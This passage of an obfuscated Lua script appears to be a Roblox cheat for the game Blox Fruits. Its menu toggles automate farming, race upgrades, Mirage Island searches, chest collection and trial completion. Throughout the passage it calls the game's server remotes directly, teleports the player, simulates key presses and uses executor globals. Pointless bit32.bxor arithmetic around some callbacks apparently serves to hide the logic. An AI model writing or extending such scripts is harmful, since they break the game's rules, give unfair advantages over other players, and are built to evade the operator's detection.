				_G.Auto_Gun = auto_Gun
			end,
		})
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.Auto_Gun then
						return
					end

					statsSetings("Gun", pSats)
				end)
			end
		end)
		Players:AddToggle({
			Name = "Auto Blox Fruit",
			Description = "",
			Default = false,
			Flag = "AutoBloxFruit",
			Callback = function(auto_DevilFruit)
				_G.Auto_DevilFruit = auto_DevilFruit
			end,
		})
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.Auto_DevilFruit then
						return
					end

					statsSetings("Devil", pSats)
				end)
			end
		end)
		Players:AddToggle({
			Name = "Auto Defense",
			Description = "",
			Default = false,
			Flag = "AutoDefense",
			Callback = function(auto_Defense)
				_G.Auto_Defense = auto_Defense
			end,
		})
		local v69 = v56
		task.spawn(function()
			while task.wait(Sec) do
				pcall(function()
					if not _G.Auto_Defense then
						return
					end

					statsSetings("Defense", pSats)
				end)
			end
		end)

		if World2 or World3 then
			v3 = v32:MakeTab({ Title = "Upgrade Race", Icon = "cloudmoon" })

			if World2 then
				v208 = v3:AddToggle({
					FarmFlags = { "AutoCyborg" },
					Name = "Auto Cyborg V1",
					Description = "Tự động Lấy Tộc Người Máy V1",
					Default = false,
					Flag = "auto_cyborg",
					Callback = function(autoCyborg)
						_G.AutoCyborg = autoCyborg

						if not autoCyborg then
							_G.AutoCyborgChest = false
							v204 = false
							v202 = false
							v203 = false
						end
					end,
				})
				local v293 = false
				local v294 = {}
				local v295 = v3:AddToggle({
					FarmFlags = { "AutoGhoul", "AutoEctoplasm" },
					Name = "Auto Ghoul V1",
					Description = "Tự động lấy tộc Ghoul",
					Default = false,
					Flag = "auto_ghoul_v1",
					Callback = function(autoGhoul)
						if _G.AutoGhoul and not autoGhoul then
							if v18 then
								v18:Cancel()
								v18 = nil
							end

							v148()
						end

						_G.AutoGhoul = autoGhoul

						if not autoGhoul then
							_G.AutoEctoplasm = false
							v293 = false
							table.clear(v294)
						end
					end,
				})
				task.spawn(function()
					while task.wait(Sec) do
						if _G.AutoGhoul then
							pcall(function()
								if tostring(plr.Data.Race.Value) == "Ghoul" then
									v295:Set(false)
									return
								end

								replicated.Remotes.CommF_:InvokeServer("Ectoplasm", "Change", 4)
								task.wait(0.5)

								if not _G.AutoGhoul then
									return
								end

								if tostring(plr.Data.Race.Value) == "Ghoul" then
									v295:Set(false)
								elseif GetM("Ectoplasm") < 100 then
									if not _G.AutoGhoul then
										return
									end

									if not _G.AutoEctoplasm then
										_G.AutoEctoplasm = true
										v293 = true
									end
								else
									if not _G.AutoGhoul then
										return
									end

									if v293 then
										_G.AutoEctoplasm = false
										v293 = false
									end

									if GetBP("Hellfire Torch") then
										replicated.Remotes.CommF_:InvokeServer("Ectoplasm", "BuyCheck", 4)

										if not _G.AutoGhoul then
											return
										end

										replicated.Remotes.CommF_:InvokeServer("Ectoplasm", "Buy", 4)
									else
										local v72 = GetConnectionEnemies("Cursed Captain")

										if v72 then
											v6.Kill(v72, _G.AutoGhoul, nil, nil, function(p)
												if not _G.AutoGhoul then
													return
												end

												_tp(p)
											end)
										else
											thread({ "Cursed Captain" }, v294, function()
												return _G.AutoGhoul
											end)
										end
									end
								end
							end)
						end
					end
				end)
				v3:AddToggle({
					FarmFlags = { "Auto_RaceV3", "AutoFarmChest", "SeaBeast1", "SailBoats" },
					Name = "Auto Upgrade Race V3",
					Description = "Tự động nâng cấp tộc lên V2 & V3",
					Default = false,
					Flag = "AutoUpgradeRaceV3",
					Callback = function(auto_RaceV)
						_G.Auto_RaceV3 = auto_RaceV

						if not auto_RaceV then
							_G.AutoFarmChest = false
							_G.SeaBeast1 = false
							_G.SailBoats = false
						end
					end,
				})
			end

			if World3 then
				local v296 = v3:AddParagraph("Full Moon Status", "")
				local v297 = v3:AddParagraph("Mirage Island Status", "")
				task.spawn(function()
					while task.wait(0.2) do
						pcall(function()
							if workspace.Map:FindFirstChild("MysticIsland") then
								v297:SetDesc("Mirage Island: True")
							elseif workspace._WorldOrigin.Locations:FindFirstChild("Mirage Island") then
								v297:SetDesc("Mirage Island: True")
							else
								v297:SetDesc("Mirage Island: False")
							end
						end)
					end
				end)
				task.spawn(function()
					local Lighting = game:GetService("Lighting")
					local v72 = {
						["http://www.roblox.com/asset/?id=9709135895"] = "0%",
						["http://www.roblox.com/asset/?id=9709139597"] = "25%",
						["http://www.roblox.com/asset/?id=9709143733"] = "50%",
						["http://www.roblox.com/asset/?id=9709149052"] = "75%",
						["http://www.roblox.com/asset/?id=9709149431"] = "100%",
						["http://www.roblox.com/asset/?id=9709149680"] = "75% (Trăng Tàn)",
						["http://www.roblox.com/asset/?id=9709150086"] = "50% (Trăng Tàn)",
						["http://www.roblox.com/asset/?id=9709150401"] = "25% (Trăng Tàn)",
					}

					while task.wait(0.5) do
						local v73 = Getmoon()

						if not (v73 and v72[v73]) then
							continue
						end

						local clockTime = Lighting.ClockTime
						local v74

						if v73 == "http://www.roblox.com/asset/?id=9709149431" then
							local format2, floor2, v75, v76

							if clockTime <= 5 then
								format2 = string.format
								floor2 = math.floor
								v75 = 5 - clockTime
								v76 = " [Will End Moon In %d Minutes]"
								v74 = format2(v76, floor2(v75))
							elseif clockTime > 5 and clockTime < 12 then
								v74 = " [Fake Moon]"
							elseif clockTime > 12 and clockTime < 18 then
								format2 = string.format
								floor2 = math.floor
								v75 = 18 - clockTime
								v76 = " [Will Full Moon In %d Minutes]"
								v74 = format2(v76, floor2(v75))
							elseif clockTime > 18 and clockTime <= 24 then
								format2 = string.format
								floor2 = math.floor
								v75 = 30 - clockTime
								v76 = " [Will End Moon In %d Minutes]"
								v74 = format2(v76, floor2(v75))
							else
								v74 = ""
							end
						elseif v73 == "http://www.roblox.com/asset/?id=9709149052" then
							if clockTime < 12 then
								v74 = string.format(" [Will Full Moon In %d Minutes]", math.floor(18 - clockTime))
							else
								v74 = not (clockTime > 12) and ""
									or string.format(" [Will Full Moon In %d Minutes]", math.floor(30 - clockTime))
							end
						else
							v74 = ""
						end

						v296:SetDesc("Moon: " .. v72[v73] .. v74)
					end
				end)
				v3:AddSection("Mirage Island Features")
				v3:AddToggle({
					FarmFlags = { "FindMirage" },
					Name = "Auto Find Mirage Island",
					Description = "Tự động tìm đảo bí ẩn",
					Default = false,
					Flag = "AutoFindMirageIsland",
					Callback = function(findMirage)
						_G.FindMirage = findMirage
					end,
				})
				task.spawn(function()
					while task.wait(0.1) do
						if _G.FindMirage then
							pcall(function()
								if workspace._WorldOrigin.Locations:FindFirstChild("Mirage Island") then
									_tp(workspace.Map.MysticIsland.Center.CFrame * CFrame.new(0, 300, 0))
									return
								end

								local v72 = CheckBoat()

								if not v72 then
									TryBuySelectedBoat()
								elseif plr.Character.Humanoid.Sit then
									repeat
										task.wait()
										local cframe = CFrame.new(-10000000, 31, 37016.25)
										local v73 = CheckEnemiesBoat()
											or CheckTerrorShark()
											or CheckPirateGrandBrigade()
										_tp(CFrame.new(-10000000, GetStableBoatHeight(31, 150, v73), 37016.25), "boat")
									until
										not _G.FindMirage
										or (cframe.Position - plr.Character.HumanoidRootPart.Position).Magnitude <= 10
										or workspace._WorldOrigin.Locations:FindFirstChild("Mirage Island")
										or not plr.Character.Humanoid.Sit

									plr.Character.Humanoid.Sit = false
								else
									local v73 = v72.VehicleSeat.CFrame * CFrame.new(0, 1, 0)
									_tp(v73, "seat")
								end
							end)
						end
					end
				end)
				local v298 = bit32.bxor(v56, 571656181)

				Players = function(highestMirage)
					_G.HighestMirage = highestMirage

					if v298 + 201552536 == 285888640 then
						return
					else
						local v74 = v298
						v298 = bit32.bxor(v74, 1551308663)
					end
				end

				callback2 = v298
				v298 = bit32.bxor(callback2, 2328467)
				v3:AddToggle({
					FarmFlags = { "HighestMirage" },
					Name = "Auto Tween To Highest Point",
					Description = "Teleport đến chỗ cao nhất trên đảo",
					Default = false,
					Flag = "AutoTweenHighestPoint",
					Callback = Players,
				})
				task.spawn(function()
					while task.wait(Sec) do
						if _G.HighestMirage then
							pcall(function()
								if not (workspace._WorldOrigin.Locations:FindFirstChild("Mirage Island") or workspace.Map:FindFirstChild("MysticIsland")) then
									return
								end

								_tp(workspace.Map.MysticIsland.Center.CFrame * CFrame.new(0, 400, 0))
							end)
						end
					end
				end)
				v3:AddToggle({
					FarmFlags = { "TPGEAR" },
					Name = "Auto Collect Gear",
					Description = "Nhặt gear xanh trên đảo",
					Default = false,
					Flag = "AutoCollectGear",
					Callback = function(tpgear)
						_G.TPGEAR = tpgear
					end,
				})
				task.spawn(function()
					while task.wait(Sec) do
						if _G.TPGEAR then
							pcall(function()
								if not (workspace._WorldOrigin.Locations:FindFirstChild("Mirage Island") or workspace.Map:FindFirstChild("MysticIsland")) then
									return
								end

								for _, child in pairs(workspace.Map:FindFirstChild("MysticIsland"):GetChildren()) do
									if child.Name == "Part" and child.ClassName == "MeshPart" then
										_tp(child.CFrame)
									end
								end
							end)
						end
					end
				end)
				v3:AddToggle({
					Name = "Change Transparency Can See",
					Description = "Thay đổi độ trong suốt của đảo để có thể nhìn thấy mọi thứ dễ dàng hơn",
					Default = false,
					Flag = "ChangeTransparencyCanSee",
					Callback = function(can)
						_G.can = can
					end,
				})
				task.spawn(function()
					while task.wait(Sec) do
						if _G.can then
							pcall(function()
								if not (workspace._WorldOrigin.Locations:FindFirstChild("Mirage Island") or workspace.Map:FindFirstChild("MysticIsland")) then
									return
								end

								for _, child in pairs(workspace.Map:FindFirstChild("MysticIsland"):GetChildren()) do
									if child.Name == "Part" then
										child.Transparency = child.ClassName == "MeshPart" and 0 or 1
									end
								end
							end)
						end
					end
				end)
				v3:AddToggle({
					FarmFlags = { "Addealer" },
					Name = "Auto Tween Advanced Fruit Dealer",
					Description = "Tự động dịch chuyển đến NPC Advanced Fruit Dealer",
					Default = false,
					Flag = "AutoTweenAdvancedFruitDealer",
					Callback = function(addealer)
						_G.Addealer = addealer
					end,
				})
				_G.CachedDealerCFrame = nil
				task.spawn(function()
					while task.wait(0.2) do
						if _G.Addealer then
							pcall(function()
								if workspace.Map:FindFirstChild("MysticIsland") then
									local advancedFruitDealer = not _G.CachedDealerCFrame
										and (workspace:FindFirstChild("NPCs") and workspace.NPCs:FindFirstChild("Advanced Fruit Dealer") or workspace:FindFirstChild("Advanced Fruit Dealer") or replicated:FindFirstChild("NPCs") and replicated.NPCs:FindFirstChild("Advanced Fruit Dealer"))

									if advancedFruitDealer then
										_G.CachedDealerCFrame = advancedFruitDealer:GetPivot()
									end

									if not _G.CachedDealerCFrame then
										return
									end

									_tp(_G.CachedDealerCFrame)
								else
									_G.CachedDealerCFrame = nil
								end
							end)
						end
					end
				end)
				v3:AddSection("Mirage Island Chests")
				v3:AddToggle({
					FarmFlags = { "FarmChestM" },
					Name = "Auto Collect Mirage Chest",
					Description = "Tự động nhặt kho báu trên đảo Mirage",
					Default = false,
					Flag = "AutoCollectMirageChest",
					Callback = function(farmChestM)
						_G.FarmChestM = farmChestM
					end,
				})
				task.spawn(function()
					while task.wait(0.2) do
						if not _G.FarmChestM or (_G.AutoFarmChest or _G.AutoCyborgChest) then
							continue
						end

						pcall(function()
							if not (workspace._WorldOrigin.Locations:FindFirstChild("Mirage Island") or workspace.Map:FindFirstChild("MysticIsland")) then
								return
							end

							if not (workspace.Map.MysticIsland.Chests:FindFirstChild("DiamondChest") or workspace.Map.MysticIsland.Chests:FindFirstChild("FragChest")) then
								return
							end

							local CollectionService = game:GetService("CollectionService")
							local character = plr.Character or plr.CharacterAdded:Wait()

							if not character then
								return
							end

							if not character:FindFirstChild("HumanoidRootPart") then
								return
							end

							local v75 = 1e999
							local position = character.HumanoidRootPart.Position
							local v76
							local total = 0
							local tagged = CollectionService:GetTagged("_ChestTagged")
							local v77 = #tagged
							local v78 = 1

							while true do
								total += v78

								if not (total <= v77) then
									break
								end

								local v79 = tagged[total]
								local magnitude = (v79:GetPivot().Position - position).Magnitude
								local selectedIsland = SelectedIsland
								local v80

								if selectedIsland then
									v80 = v79:IsDescendantOf(SelectedIsland)
								else
									v80 = not selectedIsland
								end

								if not v80 or v79:GetAttribute("IsDisabled") or not (magnitude < v75) then
									continue
								end

								v76 = v79
								v75 = magnitude
							end

							if not v76 then
								return
							end

							_tp(v76:GetPivot())
						end)
					end
				end)
				callback3 = {
					Name = "Auto Look At Moon",
					Description = "Nhìn vào Trăng và bật tộc V3",
					Default = false,
					Flag = "AutoLookAtMoon",
				}
				local v299 = bit32.bxor(v56, 968807095)

				Players = function(p)
					LookM = p
					local v76 = v299

					if bit32.bxor(v76, 303370166) == 292778317 then
						return
					else
						local v77 = v299
						v299 = bit32.bxor(v77, 1659879647)
					end
				end

				callback2 = bit32.bxor(v56, 987278412)
				v179 = v299
				v299 = bit32.bxor(v179, callback2)
				callback3.Callback = Players
				v3:AddToggle(callback3)

				function MoveCamtoMoon(callback)
					plr.CameraMode = Enum.CameraMode.LockFirstPerson
					plr.CameraMode = Enum.CameraMode.Classic
					local lastTime = tick()

					while true do
						task.wait()

						if not callback() then
							return false
						end

						workspace.CurrentCamera.CFrame = CFrame.lookAt(
							workspace.CurrentCamera.CFrame.Position,
							Lighting:GetMoonDirection() + workspace.CurrentCamera.CFrame.Position
						)

						if tick() - lastTime >= 3 then
							vim1:SendKeyEvent(true, "T", false, game)
							task.wait(0.5)
							vim1:SendKeyEvent(false, "T", false, game)
							return true
						end
					end
				end

				task.spawn(function()
					while task.wait(0.1) do
						if LookM then
							MoveCamtoMoon(function()
								return LookM
							end)
						end
					end
				end)
				v3:AddSection("Trials Quests / Misc V4")
				local v300 = v3:AddParagraph("Race V4 Status", "Checking...")
				Players = 1973868714
				task.spawn(function()
					while task.wait(1) do
						pcall(function()
							local v79, v80

							if plr.Data.Race.Value == "Draco" then
								local _
								_, v79, v80 = replicated.Remotes.CommF_:InvokeServer("UpgradeRace", "Check", 2)
							else
								local _
								_, v79, v80 = replicated.Remotes.CommF_:InvokeServer("UpgradeRace", "Check")
							end

							local v81, setDesc, format2

							if v79 == 10 then
								if not v80 then
									local _setDesc = v300.SetDesc
									return
								end

								if v80 > 0 then
									v300:SetDesc(string.format("Ready to upgrade: %d Frags (Tier: %d)", v80, v79))
									return
								end
							elseif v80 and v80 > 0 then
								v300:SetDesc(string.format("Ready to upgrade: %d Frags (Tier: %d)", v80, v79))
								return
							end

							v81 = v300
							setDesc = v81.SetDesc
							format2 = string.format

							if v79 then
								setDesc(v81, format2("Training required: %d/10", v79))
							else
								setDesc(v81, format2("Training required: %d/10", 0))
							end
						end)
					end
				end)
				local v301 = v3:AddParagraph("Pull Lever Status", "Đang kiểm tra...")
				task.spawn(function()
					local success, result = pcall(function()
						return replicated:WaitForChild("Remotes"):WaitForChild("CommF_"):InvokeServer(unpack({ "CheckTempleDoor" }))
					end)

					if not success then
						v301:SetDesc("🔴 Chưa gạt cần")
					elseif result == true then
						v301:SetDesc("🟢 Đã gạt cần")
					else
						v301:SetDesc("🔴 Chưa gạt cần")
					end
				end)
				local v302 = v3:AddToggle({
					FarmFlags = { "Lver" },
					Name = "Auto Pull Lever (Fully)",
					Description = "Tự động gạt cần",
					Default = false,
					Flag = "AutoPullLever",
					Callback = function(lver)
						_G.Lver = lver
					end,
				})
				local v303 = false
				local v304 = false
				task.spawn(function()
					while task.wait(Sec) do
						if _G.Lver then
							pcall(function()
								local commF_ = replicated:WaitForChild("Remotes"):WaitForChild("CommF_")

								if commF_:InvokeServer("CheckTempleDoor") == true then
									_G.Lver = false
									v302:Set(false)
								else
									local v82 = GetIn("Mirror Fractal")
									local v83 = GetIn("Valkyrie Helm")

									if v82 and v83 then
										local v84 = commF_:InvokeServer("RaceV4Progress", "Check")

										if v303 then
											local mysticIsland = workspace.Map:FindFirstChild("MysticIsland")

											if not (mysticIsland or workspace._WorldOrigin.Locations:FindFirstChild("Mirage Island")) then
												thread({ "Mirage Island", "MysticIsland" }, nil, function()
													local lver = _G.Lver

													if not lver then
														return lver
													end

													local mysticIsland2 = workspace.Map:FindFirstChild("MysticIsland")

													if not mysticIsland2 then
														return not workspace._WorldOrigin.Locations:FindFirstChild("Mirage Island")
													end

													return not mysticIsland2
												end)
												return
											end

											local character = plr.Character
											local humanoidRootPart = character
												and character:FindFirstChild("HumanoidRootPart")
											local humanoid = character and character:FindFirstChildOfClass("Humanoid")

											if not (mysticIsland and humanoidRootPart and humanoid) then
												return
											end

											if humanoid.Sit then
												humanoid.Sit = false
												task.wait(1)
											else
												local v85 = mysticIsland.WorldPivot * CFrame.new(0, 500, 0)

												if (v85.Position - humanoidRootPart.Position).Magnitude > 25 then
													_tp(v85)
												else
													if not MoveCamtoMoon(function()
														local lver = _G.Lver

														if not lver then
															return lver
														end

														return workspace.Map:FindFirstChild("MysticIsland") ~= nil
													end) then
														return
													end

													task.wait(17)

													if not _G.Lver then
														return
													end

													for _, part in ipairs(mysticIsland:GetChildren()) do
														if not (part:IsA("MeshPart") and part.Name == "Part" and part.Transparency == 0) then
															continue
														end

														repeat
															task.wait(0.2)
															_tp(part.CFrame)
															task.wait(0.5)
															vim1:SendKeyEvent(true, "Space", false, game)
															task.wait(0.5)
															vim1:SendKeyEvent(false, "Space", false, game)
														until
															part.Transparency == 1
															or not _G.Lver
															or not workspace.Map:FindFirstChild("MysticIsland")
															or commF_:InvokeServer("CheckTempleDoor") == true

														task.wait(0.5)
													end
												end
											end
										elseif v84 == 1 then
											commF_:InvokeServer("RaceV4Progress", "Begin")
										elseif v84 == 2 then
											local _newCFrame = CFrame.new
										elseif v84 == 3 then
											v303 = true

											if not v304 then
												commF_:InvokeServer("RaceV4Progress", "Continue")
												v304 = true
											end
										else
											if v84 ~= 4 then
												return
											end

											v303 = true
										end
									else
										local v84 = v32
										local notify = v84.Notify
										local v85 = { Title = "Auto Pull Lever" }
										v85.Content = "Thiếu: " .. (v82 and "" or "Mirror Fractal") .. (v82 and "" or v83 and "" or ", ") .. (v83 and "" or "Valkyrie Helm")
										v85.Duration = 5
										notify(v84, v85)
										_G.Lver = false
										v302:Set(false)
									end
								end
							end)
						else
							v303 = false
							v304 = false
						end
					end
				end)
				v3:AddToggle({
					FarmFlags = { "AcientOne" },
					Name = "Auto Train V4",
					Description = "Cày Train Up Tộc V4",
					Default = false,
					Flag = "AutoTrainV4",
					Callback = function(acientOne)
						_G.AcientOne = acientOne
					end,
				})
				task.spawn(function()
					while task.wait(Sec) do
						pcall(function()
							if not _G.AcientOne then
								return
							end

							replicated.Remotes.CommF_:InvokeServer("UpgradeRace", "Check")
							task.wait(0.5)
							replicated.Remotes.CommF_:InvokeServer("UpgradeRace", "Buy")
							vim1:SendKeyEvent(true, "Y", false, game)
							task.wait(Sec)
							vim1:SendKeyEvent(false, "Y", false, game)
							local v82 = GetConnectionEnemies({
								"Reborn Skeleton",
								"Living Zombie",
								"Demonic Soul",
								"Posessed Mummy",
							})

							if v82 then
								while true do
									task.wait()
									v6.Kill(v82, _G.AcientOne)
									BringEnemy()

									if not _G.AcientOne then
										break
									end

									if not v82.Parent then
										return
									end

									if v82.Humanoid.Health <= 0 then
										return
									end
								end
							else
								_tp(CFrame.new(-9505.8720703125, 172.10482788085938, 6158.9931640625))
							end
						end)
					end
				end)

				local function v305()
					local v82 = replicated.Remotes.CommF_:InvokeServer("TempleClock", "Check")
					local raceDetails = type(v82) == "table" and type(v82.RaceDetails) == "table" and v82.RaceDetails

					if not raceDetails then
						return
					end

					local v83 = (tonumber(v82.RaceLevel) or 0) < 2 and 1
						or math.min((tonumber(raceDetails.A) or 0) + (tonumber(raceDetails.B) or 0) + 2, 4)
					local selectedV4Gear = _G.SelectedV4Gear or "Omega"
					local selectedV4GearSlot = _G.SelectedV4GearSlot ~= "Auto" and _G.SelectedV4GearSlot

					if selectedV4GearSlot then
						replicated.Remotes.CommF_:InvokeServer(
							"TempleClock",
							"SpendPoint",
							selectedV4GearSlot,
							selectedV4Gear
						)
					else
						local v84 = "Gear" .. v83
						replicated.Remotes.CommF_:InvokeServer("TempleClock", "SpendPoint", v84, selectedV4Gear)
					end
				end

				v3:AddDropdown({
					Name = "Choose V4 Gear",
					Options = { "Omega", "Alpha" },
					Default = "Alpha",
					Flag = "SelectedV4Gear2",
					Callback = function(selectedV4Gear)
						_G.SelectedV4Gear = selectedV4Gear
					end,
				})
				v3:AddDropdown({
					Name = "Choose V4 Gear Slot",
					Options = { "Auto", "Gear2", "Gear3", "Gear4" },
					Default = "Auto",
					Flag = "SelectedV4GearSlot",
					Callback = function(selectedV4GearSlot)
						_G.SelectedV4GearSlot = selectedV4GearSlot
					end,
				})
				v3:AddToggle({
					Name = "Auto Choose V4 Gears",
					Description = "Tự chọn gear V4",
					Default = false,
					Flag = "AutoChooseV4Gear",
					Callback = function(autoChooseV4Gear)
						_G.AutoChooseV4Gear = autoChooseV4Gear
					end,
				})
				task.spawn(function()
					while task.wait(0.3) do
						if _G.AutoChooseV4Gear then
							v305()
						end
					end
				end)
				v3:AddToggle({
					Name = "Auto Buy Gear",
					Description = "Tự mua gear V4 khi đủ điều kiện",
					Default = false,
					Flag = "AutoBuyV4Gear",
					Callback = function(autoBuyV4Gear)
						_G.AutoBuyV4Gear = autoBuyV4Gear
					end,
				})
				task.spawn(function()
					while task.wait(0.3) do
						if _G.AutoBuyV4Gear then
							pcall(function()
								if plr.Data.Race.Value == "Draco" then
									replicated.Remotes.CommF_:InvokeServer("UpgradeRace", "Buy", 2)
									replicated.Remotes.CommF_:InvokeServer("UpgradeRace", "Buy")
								else
									local _, _, v82 = replicated.Remotes.CommF_:InvokeServer("UpgradeRace", "Check")

									if not tonumber(v82) then
										return
									end

									if not (tonumber(v82) > 0) then
										return
									end

									replicated.Remotes.CommF_:InvokeServer("UpgradeRace", "Buy")
								end
							end)
						end
					end
				end)
				v3:AddToggle({
					FarmFlags = { "TpAncientOne" },
					Name = "Teleport to Ancient One",
					Description = "Bay đến chỗ mua gear",
					Default = false,
					Flag = "AutoTpAncientOne",
					Callback = function(tpAncientOne)
						_G.TpAncientOne = tpAncientOne
					end,
				})
				v3:AddToggle({
					FarmFlags = { "TpAncientClock" },
					Name = "Teleport to Ancient Clock",
					Description = "Bay lên đồng hồ",
					Default = false,
					Flag = "AutoTpAncientClock",
					Callback = function(tpAncientClock)
						_G.TpAncientClock = tpAncientClock
					end,
				})
				task.spawn(function()
					while task.wait(Sec) do
						if _G.TpAncientOne then
							task.wait(0.3)
							_tp(CFrame.new(14838555 / 512, 14888.4267578125, -120.245849609375))
						end

						if not _G.TpAncientClock then
							continue
						end

						task.wait(0.3)
						_tp(CFrame.new(29549, 15069, -88))
					end
				end)
				local v306 = {}
				callback2 = 778786479
				v306.Agility = true
				v306["Heavenly Blood"] = true
				v306["Last Resort"] = true
				v306["Water Body"] = true
				v306["Heightened Senses"] = true
				v306["Energy Core"] = true
				local v307 = {}
				local v308 = false
				callback3 = workspace:WaitForChild("Characters")

				local function thread3(instance)
					if instance.Name == plr.Name then
						return
					else
						local humanoidRootPart = instance:WaitForChild("HumanoidRootPart", 5)

						if not humanoidRootPart then
							return
						end

						humanoidRootPart.ChildAdded:Connect(function(emitter)
							if not v308 then
								return
							end

							if not emitter:IsA("ParticleEmitter") then
								return
							end

							if not v306[emitter.Name] then
								return
							end

							if not v307[instance.Name] then
								return
							end

							replicated.Remotes.CommE:FireServer("ActivateAbility")
						end)
					end
				end

				for _, child in pairs(callback3:GetChildren()) do
					task.spawn(thread3, child)
				end

				callback3.ChildAdded:Connect(function(child)
					task.spawn(thread3, child)
				end)

				local function v310()
					local names = {}

					for _, player in pairs(ply:GetPlayers()) do
						if player ~= plr then
							table.insert(names, player.Name)
						end
					end

					return names
				end

				local v311 = v3:AddDropdown({
					Name = "Choose Player To Turn V3",
					Options = v310(),
					MultiSelect = true,
					Flag = "AutoV3Target_Flag",
					Callback = function(value)
						v307 = {}

						if type(value) == "table" then
							for k, item in pairs(value) do
								local v86

								if type(k) == "string" and item then
									v86 = v307
									item = k
								elseif type(item) == "string" then
									v86 = v307
								else
									continue
								end

								v86[item] = true
							end
						else
							if type(value) ~= "string" then
								return
							end

							if value ~= "" then
								v307[value] = true
							end
						end
					end,
				})
				v3:AddToggle({
					Name = "Enable Auto V3",
					Description = "Tự động bật V3 khi người khác bật",
					Default = false,
					Flag = "AutoV3Target_Toggle",
					Callback = function(p)
						v308 = p
					end,
				})
				v3:AddButton({
					Name = "Refresh List Player",
					Callback = function()
						if not v311.Refresh then
							return
						end

						v311:Refresh(v310())
					end,
				})
				local v312 = {}
				v312.Ghoul = "Trial of Carnage"
				callback3 = bit32.band(v2, callback2)
				v312.Mink = "Trial of Speed"
				v312.Human = "Trial of Strength"
				v312.Fishman = "Trial of Water"
				v312.Skypiea = "Trial of the King"
				v312.Cyborg = "Trial of the Machine"

				local function v313(value): boolean
					local child = workspace._WorldOrigin.Locations:FindFirstChild(v312[value] or "")

					if not child then
						return false
					end

					local humanoidRootPart = plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")

					if not humanoidRootPart then
						return false
					end

					return (humanoidRootPart.Position - child.Position).Magnitude <= 1500
				end

				local function v314(value)
					if not plr.PlayerGui.Main.TopHUDList.RaidTimer.Visible then
						return true
					end

					if value ~= "Cyborg" then
						if value == "Fishman" or value == "Skypiea" then
							local templeofTime = workspace.Map:FindFirstChild("Temple of Time")

							if templeofTime and templeofTime.FFABorder.Forcefield.Transparency == 0 then
								return true
							end
						end

						if value ~= "Skypiea" then
							local child = workspace._WorldOrigin.Locations:FindFirstChild(v312[value] or "")
							local v87 = not child

							if not child then
								return v87
							end

							return plr:DistanceFromCharacter(child.Position) > 1000
						end

						return plr:DistanceFromCharacter(workspace.Map.SkyTrial.Model.FinishPart.Position) > 1000
					end

					return false
				end

				function GetSeaBeastTrial()
					if not workspace.Map:FindFirstChild("FishmanTrial") then
						return nil
					end

					local trialofWater = workspace._WorldOrigin.Locations:FindFirstChild("Trial of Water")

					if not trialofWater then
						return
					end

					for _, v87 in next, workspace.SeaBeasts:GetChildren() do
						if
							v87.Name:find("SeaBeast")
							and v87:FindFirstChild("HumanoidRootPart")
							and (v87.HumanoidRootPart.Position - trialofWater.Position).Magnitude <= 1500
							and v87.Health.Value > 0
						then
							return v87
						end
					end
				end

				v3:AddToggle({
					FarmFlags = { "AutoTrialRace" },
					Name = "Auto Complete Trial Race",
					Description = "Tự động đến cửa tộc và hoàn thành thử thách up tộc",
					Default = false,
					Flag = "AutoCompleteTrialRace",
					Callback = function(autoTrialRace)
						_G.AutoTrialRace = autoTrialRace
						local _g = _G

						if autoTrialRace then
							_g.TrialPhase = "door"
						else
							_g.TrialPhase = nil
						end
					end,
				})
				v3:AddToggle({
					Name = "Reset After Trial",
					Description = "Tự reset sau khi hoàn thành trial",
					Default = false,
					Flag = "ResetAfterTrial",
					Callback = function(resetAfterTrial)
						_G.ResetAfterTrial = resetAfterTrial
					end,
				})
				local v315 = bit32.bxor(callback3, 470174027)
				local v316 = 475418204

				callback3 = function()
					local spawn = task.spawn

					if v315 + 212222661 ~= 497084235 then
						local v90 = v315
						v315 = bit32.bxor(v90, 3256169243)
					end

					spawn(function()
						while task.wait(0.1) do
							pcall(function()
								if not _G.ResetAfterTrial then
									return
								end

								local templeofTime = workspace.Map:FindFirstChild("Temple of Time")
								local ffaBorder = templeofTime and templeofTime:FindFirstChild("FFABorder")
								local forcefield = ffaBorder and ffaBorder:FindFirstChild("Forcefield")

								if not forcefield then
									return
								end

								if forcefield.Transparency == 1 then
									return
								else
									local humanoid = plr.Character and plr.Character:FindFirstChildOfClass("Humanoid")

									if not humanoid then
										return
									end

									humanoid.Health = 0
								end
							end)
						end
					end)
					v316 = (bit32.bxor)(429246684, 96700033)
				end

				v2 = bit32.bxor(callback2, 719321413)
				v179 = v315
				v315 = bit32.bxor(v179, v2)
				callback3()
				v2 = (callback2 + v316) % 4294967296
				callback2 = v2 ~= v2 and 0 or v2 - v2 % 1
				task.spawn(function()
					while task.wait(Sec) do
						pcall(function()
							if not _G.AutoTrialRace then
								return
							end

							local value = tostring(plr.Data.Race.Value)

							if _G.TrialPhase == "door" then
								if v313(value) then
									if not plr.PlayerGui.Main.TopHUDList.RaidTimer.Visible then
										return
									end

									_G.TrialPhase = "complete"
								elseif value == "Mink" then
									_tp(CFrame.new(7429289 / 256, 14889.4267578125, -379.2682800292969))
								elseif value == "Fishman" then
									_tp(CFrame.new(14450717 / 512, 14889.4267578125, -210.5872039794922))
								elseif value == "Cyborg" then
									_tp(CFrame.new(28492.4140625, 14894.4267578125, -422.1100158691406))
								elseif value == "Skypiea" then
									_tp(CFrame.new(14831313 / 512, 14918.0751953125, 234.31198120117188))
								elseif value == "Ghoul" then
									_tp(CFrame.new(14680433 / 512, 14889.1279296875, 454.5961608886719))
								else
									if value ~= "Human" then
										return
									end

									_tp(CFrame.new(14969495 / 512, 14889.4267578125, -206.94955444335938))
								end
							else
								if _G.TrialPhase ~= "complete" then
									return
								end

								local child = workspace._WorldOrigin.Locations:FindFirstChild(v312[value] or "")

								if value == "Mink" then
									repeat
										task.wait()

										if not _G.AutoTrialRace or v314(value) then
											break
										end

										_tp(workspace.StartPoint.CFrame * CFrame.new(0, 2, 0))
									until not _G.AutoTrialRace or v314(value)
								elseif value == "Fishman" then
									if child and plr:DistanceFromCharacter(child.Position) < 1500 then
										local v92 = GetSeaBeastTrial()

										repeat
											task.wait()

											if
												not _G.AutoTrialRace
												or v314(value)
												or not (v92 and v92.Parent)
												or v92.Health.Value <= 0
											then
												break
											end

											local humanoidRootPart = v92.HumanoidRootPart
											local getgenv = getgenv()
											getgenv.Mousepos = CFrame.new(
												humanoidRootPart.Position.X,
												40,
												humanoidRootPart.Position.Z
											)

